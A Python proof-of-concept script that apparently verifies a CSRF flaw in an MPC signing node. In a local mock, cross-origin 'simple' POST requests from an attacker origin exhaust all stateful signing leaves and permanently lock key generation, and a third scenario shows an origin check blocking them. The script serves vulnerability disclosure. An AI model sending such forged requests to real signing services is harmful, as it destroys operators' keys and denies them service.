#!/usr/bin/env python3
"""Clean-room verifier for SHRINCS-MPC cross-origin simple-request CSRF leaf burn & keygen lock.

Models the exact HTTP parsing and service state transitions at
PIN-R1-impl-mpc (pGerhart/SHRINCS-MPC @ 431a01456b2376fb9bb0082ba7da2b19af1822e0):
  - node/src/http.rs L15-24 (query), L51-152 (serve: reads only line 0, ignores
    Origin / Referer / Sec-Fetch-Site / Content-Type / body, routes POST /keygen,
    POST /sign, POST /sign_stateless purely from URL query params)
  - node/src/service.rs L73-119 (Node::keygen: permanent KeyExists lock),
    L131-165 (Node::sign: burns stateful leaf into journal + self.used before MPC)

Verifies against WHATWG Fetch CORS-safelisted simple-request criteria over local
AF_UNIX socketpairs (no network access needed).
"""

import socket
import threading
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Tuple

# WHATWG Fetch standard: CORS-safelisted request methods and Content-Type values
# that a browser sends cross-origin WITHOUT triggering an OPTIONS preflight.
CORS_SAFELISTED_METHODS = {"GET", "HEAD", "POST"}
CORS_SAFELISTED_CONTENT_TYPES = {
    "application/x-www-form-urlencoded",
    "multipart/form-data",
    "text/plain",
}
CORS_SAFELISTED_CUSTOM_HEADERS = {
    "accept",
    "accept-language",
    "content-language",
    "content-type",
    "range",
}


def is_browser_simple_request_no_preflight(
    method: str, content_type: Optional[str], extra_headers: Dict[str, str]
) -> bool:
    """Return True iff WHATWG Fetch dispatches this cross-origin request with NO preflight."""
    if method not in CORS_SAFELISTED_METHODS:
        return False
    if content_type is not None:
        mime = content_type.split(";", 1)[0].strip().lower()
        if mime not in CORS_SAFELISTED_CONTENT_TYPES:
            return False
    for h in extra_headers:
        hl = h.lower()
        # Browser-managed headers (Host, Origin, Referer, Sec-Fetch-*, Content-Length)
        # do not trigger preflight; only author-set non-safelisted headers do.
        if hl not in CORS_SAFELISTED_CUSTOM_HEADERS and hl not in {
            "host",
            "origin",
            "referer",
            "sec-fetch-site",
            "sec-fetch-mode",
            "sec-fetch-dest",
            "content-length",
        }:
            return False
    return True


def http_query(url: str) -> Dict[str, str]:
    """Exact mirror of node/src/http.rs L15-24."""
    if "?" not in url:
        return {}
    _, q = url.split("?", 1)
    out: Dict[str, str] = {}
    for kv in q.split("&"):
        if "=" in kv:
            k, v = kv.split("=", 1)
            out[k] = v
    return out


@dataclass
class MockMpcService:
    """Exact state-transition mirror of node/src/service.rs L49-165."""

    key_capacity: Optional[int] = None
    key_desc: Optional[str] = None
    used_leaves: Dict[int, str] = field(default_factory=dict)
    journal_lines: List[str] = field(default_factory=list)

    def keygen(self, depth: int, balanced: bool) -> Tuple[bool, str]:
        if self.key_capacity is not None:
            return False, '{"ok":false,"error":"key already exists"}'
        max_d = 16 if balanced else 255
        if not (1 <= depth <= max_d):
            return False, '{"ok":false,"error":"bad depth"}'
        self.key_capacity = (1 << depth) if balanced else (depth + 1)
        self.key_desc = f"{'balanced' if balanced else 'unbalanced'}({depth})"
        self.used_leaves.clear()
        return True, f'{{"ok":true,"signatures":{self.key_capacity}}}'

    def sign(self, msg: bytes, ctx: bytes) -> Tuple[bool, str]:
        if len(ctx) > 255:
            return False, '{"ok":false,"error":"bad request"}'
        if self.key_capacity is None:
            return False, '{"ok":false,"error":"no key"}'
        state = len(self.used_leaves)
        if state >= self.key_capacity:
            return False, '{"ok":false,"error":"all stateful leaves used"}'
        tag = f"msg:{msg.hex()}:ctx:{ctx.hex()}"
        self.journal_lines.append(f"pk {state} {tag}")
        self.used_leaves[state] = tag
        return True, f'{{"ok":true,"leaf":{state}}}'


def handle_http_serve(conn: socket.socket, svc: MockMpcService, *, enforce_origin_check: bool = False) -> None:
    """Exact mirror of node/src/http.rs L51-152."""
    head = bytearray()
    while b"\r\n\r\n" not in head:
        chunk = conn.recv(4096)
        if not chunk:
            return
        head.extend(chunk)
    text = head.decode("utf-8", errors="replace")
    lines = text.splitlines()
    line = lines[0] if lines else ""

    # Optional fix: reject cross-site Origin / Sec-Fetch-Site or non-JSON Content-Type
    if enforce_origin_check:
        hdrs = {}
        for hl in lines[1:]:
            if ":" in hl:
                k, v = hl.split(":", 1)
                hdrs[k.strip().lower()] = v.strip().lower()
        if hdrs.get("origin") or hdrs.get("sec-fetch-site") == "cross-site":
            body = '{"ok":false,"error":"cross-origin forbidden"}'
            conn.sendall(
                f"HTTP/1.1 403 Forbidden\r\nContent-Length: {len(body)}\r\nConnection: close\r\n\r\n{body}".encode()
            )
            return

    # Baseline (node/src/http.rs L70-128): ignores ALL headers and body; parses only line 0!
    parts = line.split(" ")
    method = parts[0] if len(parts) > 0 else ""
    url = parts[1] if len(parts) > 1 else ""
    ver = parts[2] if len(parts) > 2 else ""
    if not ver.startswith("HTTP/"):
        conn.sendall(b"HTTP/1.1 400 Bad Request\r\n\r\n")
        return

    q = http_query(url)
    path = url.split("?", 1)[0]
    if method == "POST" and path == "/keygen":
        shape = q.get("shape")
        balanced = True if shape in (None, "balanced") else (False if shape == "unbalanced" else None)
        try:
            depth = int(q["depth"])
        except (KeyError, ValueError):
            depth = None
        if depth is not None and 0 <= depth <= 255 and balanced is not None:
            _, body = svc.keygen(depth, balanced)
        else:
            body = '{"ok":false,"error":"bad request"}'
    elif method == "POST" and path == "/sign":
        try:
            msg = bytes.fromhex(q["msg"])
            ctx = bytes.fromhex(q["ctx"])
            _, body = svc.sign(msg, ctx)
        except (KeyError, ValueError):
            body = '{"ok":false,"error":"bad request"}'
    else:
        body = '{"ok":false,"error":"bad request"}'

    conn.sendall(
        f"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {len(body)}\r\nConnection: close\r\n\r\n{body}".encode()
    )


def send_raw_http(svc: MockMpcService, raw_req: bytes, *, enforce_origin_check: bool = False) -> str:
    c, s = socket.socketpair(socket.AF_UNIX, socket.SOCK_STREAM)
    t = threading.Thread(target=handle_http_serve, args=(s, svc), kwargs={"enforce_origin_check": enforce_origin_check})
    t.start()
    c.sendall(raw_req)
    c.shutdown(socket.SHUT_WR)
    resp = c.recv(8192).decode("utf-8", errors="replace")
    t.join()
    c.close()
    s.close()
    return resp


def main() -> None:
    print("=== Scenario 1: Blind cross-origin simple-request POST /sign leaf exhaustion ===")
    svc = MockMpcService()
    ok, _ = svc.keygen(depth=2, balanced=True)  # 2^2 = 4 finite stateful leaves
    assert ok and svc.key_capacity == 4

    # Three distinct browser simple-request POST forms (zero CORS preflight)
    content_types = [
        ("application/x-www-form-urlencoded", "ignored_form_field=1"),
        ("text/plain;charset=UTF-8", "ignored plain body"),
        ("multipart/form-data; boundary=----b", "------b--\r\n"),
        ("text/plain", ""),
    ]
    for i, (ct, body) in enumerate(content_types):
        hdrs = {
            "Host": "127.0.0.1:9000",
            "Origin": "https://evil.example",
            "Referer": "https://evil.example/page.html",
            "Sec-Fetch-Site": "cross-site",
            "Sec-Fetch-Mode": "no-cors",
            "Content-Type": ct,
            "Content-Length": str(len(body)),
        }
        assert is_browser_simple_request_no_preflight("POST", ct, hdrs)
        req = (
            f"POST /sign?msg={i:064x}&ctx= HTTP/1.1\r\n"
            + "".join(f"{k}: {v}\r\n" for k, v in hdrs.items())
            + "\r\n"
            + body
        ).encode()
        resp = send_raw_http(svc, req)
        assert f'"leaf":{i}' in resp, f"Expected leaf {i} burned, got {resp}"

    assert len(svc.used_leaves) == 4
    assert len(svc.journal_lines) == 4
    # Next legitimate operator /sign fails with all stateful leaves exhausted!
    honest_resp = send_raw_http(
        svc, b"POST /sign?msg=deadbeef&ctx= HTTP/1.1\r\nHost: 127.0.0.1:9000\r\n\r\n"
    )
    assert "all stateful leaves used" in honest_resp
    print(
        f"[Scenario 1 PASS] 4 blind cross-origin simple-request POSTs (no preflight) burned "
        f"{len(svc.used_leaves)}/{svc.key_capacity} leaves; honest /sign failed with 'all stateful leaves used'."
    )

    print("\n=== Scenario 2: Blind cross-origin simple-request POST /keygen permanent 2-leaf lock ===")
    fresh_svc = MockMpcService()
    ct = "application/x-www-form-urlencoded"
    hdrs = {
        "Host": "127.0.0.1:9000",
        "Origin": "https://evil.example",
        "Sec-Fetch-Site": "cross-site",
        "Sec-Fetch-Mode": "no-cors",
        "Content-Type": ct,
        "Content-Length": "0",
    }
    assert is_browser_simple_request_no_preflight("POST", ct, hdrs)
    req_kg = (
        "POST /keygen?depth=1&shape=unbalanced HTTP/1.1\r\n"
        + "".join(f"{k}: {v}\r\n" for k, v in hdrs.items())
        + "\r\n"
    ).encode()
    resp_kg = send_raw_http(fresh_svc, req_kg)
    assert '"signatures":2' in resp_kg
    assert fresh_svc.key_desc == "unbalanced(1)" and fresh_svc.key_capacity == 2
    honest_kg = send_raw_http(
        fresh_svc, b"POST /keygen?depth=16&shape=balanced HTTP/1.1\r\nHost: 127.0.0.1:9000\r\n\r\n"
    )
    assert "key already exists" in honest_kg
    print(
        "[Scenario 2 PASS] Single blind cross-origin POST /keygen?depth=1&shape=unbalanced "
        "permanently locked cluster to 2-leaf tree; honest depth=16 keygen rejected with 'key already exists'."
    )

    print("\n=== Scenario 3: Fixed handler blocks cross-origin requests before state mutation ===")
    fixed_svc = MockMpcService()
    fixed_svc.keygen(depth=2, balanced=True)
    resp_blocked = send_raw_http(fixed_svc, req, enforce_origin_check=True)
    assert "403 Forbidden" in resp_blocked
    assert len(fixed_svc.used_leaves) == 0
    print("[Scenario 3 PASS] Origin/Sec-Fetch-Site gate rejected cross-origin POST with 403; 0 leaves burned.")
    print("\nALL ASSERTIONS PASSED.")


if __name__ == "__main__":
    main()
